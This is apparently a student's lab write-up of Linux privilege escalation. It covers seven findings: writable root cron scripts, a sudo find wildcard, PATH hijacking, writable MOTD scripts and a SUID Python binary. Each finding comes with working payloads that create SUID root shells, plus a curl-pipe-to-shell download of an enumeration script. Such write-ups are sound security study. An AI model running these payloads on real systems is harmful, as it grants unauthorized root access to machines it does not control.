Enumeration:

<img width="613" height="455" alt="image" src="https://github.com/user-attachments/assets/276fe7aa-0f00-4c38-b31b-fd1fc266435b" />

### Screenshot 1: Initial Access and Sudo Permissions

**What I did:** I accessed `ws-01` as `bthomas` and ran `id; sudo -l` to identify my user privileges and check which commands I could execute with elevated permissions.

**What the screenshot shows:** The `id` command confirmed that `bthomas` has UID 1004 and belongs to the `lab` group (GID 1011). The `sudo -l` output revealed two commands that can be executed without a password:

- `(ALL) NOPASSWD: /usr/bin/find /opt/lab/tools/*`
- `(ALL) NOPASSWD: /opt/lab/tools/probe.sh`

The wildcard in the `find` permission may allow additional arguments to be passed, potentially creating a privilege escalation opportunity. This finding leads to **V2**.

<img width="706" height="440" alt="image" src="https://github.com/user-attachments/assets/42474232-dcba-4329-8e01-bb31839f95df" />


### Screenshot 2: Automated Enumeration with LinPEAS

**What I did:** I downloaded and executed LinPEAS from the PEASS-ng GitHub repository using `curl -sL .../linpeas.sh | sh` to automatically scan the system for potential privilege escalation vulnerabilities.

**What the screenshot shows:** LinPEAS running on `ws-01` under the `bthomas` account. The tool was used to identify possible security weaknesses and privilege escalation paths. I then used manual commands to investigate and verify the findings.

<img width="579" height="337" alt="image" src="https://github.com/user-attachments/assets/f8713618-e317-4e55-9047-006de42580f4" />

<img width="356" height="321" alt="image" src="https://github.com/user-attachments/assets/d341775b-7f68-44df-96a8-3228463d03c4" />

<img width="608" height="413" alt="image" src="https://github.com/user-attachments/assets/77278837-403a-4f37-b468-fec438c823b8" />


### Screenshots 3–5: Manual Privilege Escalation Enumeration

**What I did:** I manually investigated several common privilege escalation methods to identify potential vulnerabilities that could allow elevated access.

| Command | Purpose |
|---------|---------|
| `find / -perm -4000 -type f 2>/dev/null` | Identify files with SUID permissions |
| `ls -la /etc/cron.d/ /etc/crontab` | Inspect scheduled system tasks |
| `grep -R "" /etc/cron.d/` | Review configured cron jobs |
| `find /opt /usr/local /etc -writable -type f 2>/dev/null` | Locate files that my current user can modify |
| `cat /etc/profile.d/*.sh` | Examine login scripts and PATH configurations |

**What the screenshots show:**

- **Screenshot 3 – SUID Enumeration:** The scan identified standard SUID binaries along with `/opt/lab/bin/python3`, which has SUID root permissions. This presents a potential privilege escalation path explored in **V7**.

- **Screenshot 4 – Cron Jobs:** I discovered three custom scheduled tasks running as root every five minutes:
  - `lab-backup` executes `/opt/lab/bin/backup.sh` (**V1**).
  - `lab-rotate` executes `/opt/lab/scripts/rotate.sh` (**V3**).
  - `lab-agent` executes `/opt/lab/bin/agent` (**V4**).

- **Screenshot 5 – Writable Files:** The enumeration revealed that `bthomas` has write permissions on `/opt/lab/bin/backup.sh` and `/opt/lab/scripts/rotate.sh`. Since these scripts are executed by root through cron, they represent potential privilege escalation vulnerabilities associated with **V1** and **V3**.

- **Screenshot 5 – Login Environment:** I also examined scripts within `/etc/profile.d/` to understand how the system configures environment variables and the PATH. This investigation relates to **V5**.


<img width="531" height="51" alt="image" src="https://github.com/user-attachments/assets/fd93be9e-6083-47fb-9812-3c04ba6afe6b" />

**What I did:** I identified that `/opt/lab/bin` had world-writable permissions (`0777`) and that the root cron job `/etc/cron.d/lab-backup` executed `backup.sh` every five minutes. I modified the script to copy `/bin/bash` to `/tmp/rootshell` and assign it SUID permissions. I also added a second payload to save the output of `id` to `/tmp/pwned_1`. After allowing the cron job to execute, I used `/tmp/rootshell -p` to gain elevated access and ran the Python command below to attempt to establish a root shell.

```bash
/opt/lab/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

**What the screenshot shows:** The terminal displays the Python privilege escalation command followed by a `root@ws-09` shell prompt. However, the `id` output still reports `uid=0(root)` with `gid=1004(bthomas)` and membership in the `lab` group. This confirms that the process obtained root user privileges while retaining the original user's group identity.

**V1 Finding:** A world-writable directory containing scripts executed by root creates a privilege escalation vulnerability. An unprivileged user can modify these scripts and potentially execute commands with root permissions when the scheduled task runs.



V2

<img width="319" height="45" alt="image" src="https://github.com/user-attachments/assets/621227f6-651f-40df-9e1d-4afa6cb5d297" />

### Screenshot 7: Privilege Escalation Through Sudo Find Permissions (V2)

**What I did:** I discovered that `bthomas` could execute `/usr/bin/find /opt/lab/tools/*` with root privileges without entering a password (`NOPASSWD`). The wildcard in the sudo configuration allowed additional arguments to be passed to `find`. I used the `-exec` option to launch a Bash shell with root privileges.

```bash
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
```

**What the screenshot shows:** Starting from the `bthomas@ws-01` prompt, I executed the `sudo find` command. The system displayed a warning that `/etc/sudoers.d/lab-extra` was world-writable. Despite this warning, the command successfully opened a root shell. Running `id` confirmed full root privileges with `uid=0(root)`, `gid=0(root)`, and `groups=0(root)`.

**V2 Finding:** The sudo configuration allowed an unprivileged user to abuse the `find` command to execute a root shell. The world-writable sudoers file also presents a separate security concern, as unauthorized users may be able to modify sudo permissions.

V3

<img width="332" height="92" alt="image" src="https://github.com/user-attachments/assets/903d8957-e73c-420f-8922-431250d498ad" />

### Screenshot 8: Privilege Escalation Through Writable Cron Script (V3)

**What I did:** I discovered that `/opt/lab/scripts/rotate.sh` was world-writable and executed as root by the scheduled cron job `/etc/cron.d/lab-rotate`. I modified the script to copy `/bin/bash` to `/tmp/rootshell` and assign it SUID permissions. After allowing the cron job to execute, I ran the modified Bash executable to obtain elevated privileges.

```bash
/tmp/rootshell -p
```

**What the screenshot shows:** Executing `/tmp/rootshell -p` successfully opened a privileged shell. Running `id` confirmed that the effective user ID was `euid=0(root)`, while the original user ID remained `uid=1004(bthomas)`. I also verified that `/tmp/pwned_3` was owned by root and displayed the modified contents of `rotate.sh` using `cat`. The terminal showed a permission denied error when attempting to overwrite `/tmp/rootshell`, but the existing SUID shell remained functional.

**V3 Finding:** A world-writable script executed by a root cron job allowed an unprivileged user to modify commands that would later run with elevated permissions. This vulnerability enabled the creation of a SUID Bash executable, providing a method of gaining root privileges.


V4

<img width="416" height="77" alt="image" src="https://github.com/user-attachments/assets/9b0aadd6-6d0d-412e-a582-219c94794c47" />

### Screenshot 9: Privilege Escalation Through Writable Cron Directory (V4)

**What I did:** I discovered that `/etc/cron.d/lab-agent` was configured to execute `/opt/lab/bin/agent` as root. However, the executable did not exist, and the directory was writable. I created the missing `agent` script containing a payload that copies `/bin/bash` to `/tmp/rootshell` and assigns it SUID permissions. I then made the script executable and waited for the scheduled cron job to run.

**What the screenshot shows:** Running `/tmp/rootshell -p` successfully opened a privileged shell. The `id` command confirmed that the effective user ID was `euid=0(root)`, while the original user remained `uid=1004(bthomas)`. I also used `cat` to verify the contents of `/opt/lab/bin/agent`, confirming that the script contained the following payload:

```bash
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
```

**V4 Finding:** A root cron job referencing a missing executable in a writable directory created a privilege escalation vulnerability. An unprivileged user could create the expected executable and have their commands executed with root permissions when the scheduled task runs.

V5

<img width="454" height="38" alt="image" src="https://github.com/user-attachments/assets/fdaea5a1-00a1-4cd2-b18c-6bc91d67a177" />

### Screenshot 10: Privilege Escalation Through PATH Hijacking (V5)

**What I did:** I identified that `/etc/profile.d/lab-path.sh` added `/opt/lab/bin` to the beginning of the system's PATH. Since this directory was writable, I created a fake `ls` executable that copied `/bin/bash` to `/tmp/rootshell` and assigned it SUID permissions before executing the legitimate `/usr/bin/ls`. This created a potential privilege escalation opportunity whenever the modified PATH was used to execute `ls` with elevated privileges.

**What the screenshot shows:** I executed `/tmp/rootshell -p` to access a privileged shell, then ran the following Python command to obtain full root privileges:

```bash
python3 -c 'import os; os.setuid(0); os.setgid(0); os.execl("/bin/bash", "bash")'
```

Running `id` confirmed that the shell had `uid=0(root)` and `gid=0(root)`, while retaining membership in the `bthomas` and `lab` groups.

**V5 Finding:** Placing a writable directory at the beginning of PATH creates a command hijacking vulnerability. An attacker can create a malicious executable with the same name as a legitimate system command. If a privileged process executes that command through the affected PATH, the attacker's code may run with elevated permissions.

**Note:** The screenshot confirms root access through the existing SUID shell and Python command, but does not directly show the PATH configuration, fake `ls` script, or execution of the PATH hijacking payload.


V6

<img width="598" height="264" alt="image" src="https://github.com/user-attachments/assets/6ee0385f-2394-4f5c-bde0-760b0ceed5a9" />

### Screenshot 11: Privilege Escalation Through Writable MOTD Scripts (V6)

**What I did:** I discovered that `/etc/update-motd.d/` was world-writable, allowing unprivileged users to create or modify login scripts. I created a script named `99-lab-pwn` containing a payload that copies `/bin/bash` to `/tmp/rootshell` and assigns it SUID permissions. I then logged in through SSH as `bthomas` to trigger the login process and test the vulnerability.

**What the screenshot shows:** After logging into `ws-09` as `bthomas`, I ran `ls -la /tmp/rootshell` and confirmed that the file was owned by root and had SUID permissions (`-rwsr-xr-x`). I then executed `/tmp/rootshell -p` to obtain elevated privileges and used the following Python command to establish a full root shell:

```bash
python3 -c 'import os; os.setuid(0); os.setgid(0); os.execl("/bin/bash", "bash")'
```

Running `id` confirmed successful privilege escalation with `uid=0(root)` and `gid=0(root)`. I also examined `/etc/update-motd.d/99-lab-pwn` to verify that it contained my payload:

```bash
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
```

**V6 Finding:** A world-writable MOTD script directory creates a potential privilege escalation vulnerability. If a privileged login process executes attacker-controlled scripts, an unprivileged user may be able to execute commands with root permissions. The screenshot confirms that a root-owned SUID shell was present and successfully used to obtain root access.

V7

<img width="531" height="51" alt="image" src="https://github.com/user-attachments/assets/03266c7f-5a00-4c4b-b619-1baf854d6389" />

### Screenshot 12: Privilege Escalation Through SUID Python Binary (V7)

**What I did:** I identified that `/opt/lab/bin/python3` was owned by root and had the SUID permission enabled. I used this executable to run a Python command that sets the user ID to root and launches a Bash shell, allowing me to escalate privileges directly.

```bash
/opt/lab/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

**What the screenshot shows:** Starting from the `bthomas@ws-09` prompt, I executed the Python command and successfully obtained a root shell. Running `id` confirmed that the user ID changed to `uid=0(root)`, while the group ID remained `gid=1004(bthomas)` with membership in the `lab` group.

**V7 Finding:** A root-owned Python interpreter with SUID permissions creates a serious privilege escalation vulnerability. Since Python can execute operating system commands, an unprivileged user can abuse the SUID executable to change their user ID and launch a shell with root privileges.